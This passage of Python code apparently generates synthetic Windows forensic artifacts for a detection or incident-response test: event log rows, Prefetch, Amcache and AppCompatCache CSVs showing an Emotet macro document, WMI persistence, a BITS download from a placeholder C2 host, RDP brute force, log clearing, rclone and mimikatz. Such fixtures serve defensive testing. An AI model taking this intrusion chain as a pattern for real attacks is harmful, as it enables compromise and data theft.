    ev(1116, "Microsoft-Windows-Windows Defender/Operational", T0 - timedelta(hours=26),
       {"Threat Name": "TrojanDownloader:O97M/Emotet.SS!MTB", "Path": "file:_C:\\Users\\alice\\Downloads\\Invoice_2026.docm",
        "Process Name": "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE", "Detection User": "WS01\\alice", "Action Name": "Not Applicable"})
    ev(5001, "Microsoft-Windows-Windows Defender/Operational", T0 - timedelta(hours=18), {"Product Name": "Microsoft Defender Antivirus"})
    ev(5861, "Microsoft-Windows-WMI-Activity/Operational", T0 - timedelta(hours=17),
       {"Namespace": "//./root/subscription", "ESS": "SysUpdFilter", "CONSUMER": "CommandLineEventConsumer=\"SysUpd\"",
        "PossibleCause": "Binding EventFilter: SELECT * FROM __InstanceModificationEvent"})
    ev(59, "Microsoft-Windows-Bits-Client/Operational", T0 - timedelta(hours=16), {"name": "updjob", "url": f"http://{C2}/p.exe"})
    ev(59, "Microsoft-Windows-Bits-Client/Operational", T0 - timedelta(hours=16), {"name": "WU", "url": "http://dl.delivery.mp.microsoft.com/x.cab"})
    ev(1149, "Microsoft-Windows-TerminalServices-RemoteConnectionManager/Operational", base_t + timedelta(minutes=6),
       {"Param1": "alice", "Param2": "WS01", "Param3": BRUTE_IP})
    ev(1102, "Security", T0 - timedelta(hours=1), {"SubjectUserName": "alice", "SubjectDomainName": "WS01"})
    write_csv(ez / "20261201_EvtxECmd_Output.csv", ["RecordNumber", "EventId", "TimeCreated", "Channel", "Computer", "Payload", "ExecutableInfo"], rows)

    write_csv(ez / "20261201_WS01_PECmd_Output.csv", ["SourceFilename", "ExecutableName", "RunCount", "LastRun", "FilesLoaded"],
              [{"SourceFilename": "C:\\Windows\\Prefetch\\RCLONE.EXE-1A2B3C4D.pf", "ExecutableName": "RCLONE.EXE", "RunCount": 3,
                "LastRun": (T0 - timedelta(hours=3)).strftime("%Y-%m-%d %H:%M:%S"),
                "FilesLoaded": "\\VOLUME{01d9-abcd}\\WINDOWS\\SYSTEM32\\NTDLL.DLL, \\VOLUME{01d9-abcd}\\USERS\\ALICE\\APPDATA\\ROAMING\\RC\\RCLONE.EXE"},
               {"SourceFilename": "C:\\Windows\\Prefetch\\NOTEPAD.EXE-11111111.pf", "ExecutableName": "NOTEPAD.EXE", "RunCount": 9,
                "LastRun": (T0 - timedelta(days=1)).strftime("%Y-%m-%d %H:%M:%S"),
                "FilesLoaded": "\\VOLUME{01d9-abcd}\\WINDOWS\\SYSTEM32\\NOTEPAD.EXE"}])
    write_csv(ez / "20261201_Amcache_UnassociatedFileEntries.csv", ["FullPath", "SHA1", "FileKeyLastWriteTimestamp"],
              [{"FullPath": "c:\\users\\public\\mimikatz.exe", "SHA1": "e3b0c44298fc1c149afbf4c8996fb92427ae41e4",
                "FileKeyLastWriteTimestamp": (T0 - timedelta(hours=19)).strftime("%Y-%m-%d %H:%M:%S")}])
    write_csv(ez / "20261201_SYSTEM_AppCompatCache.csv", ["ControlSet", "CacheEntryPosition", "Path", "LastModifiedTimeUTC", "Executed"],
              [{"ControlSet": 1, "CacheEntryPosition": 0, "Path": "C:\\Users\\alice\\Downloads\\Invoice_2026_viewer.exe",
                "LastModifiedTimeUTC": (T0 - timedelta(hours=26)).strftime("%Y-%m-%d %H:%M:%S"), "Executed": "NA"}])
    return ez
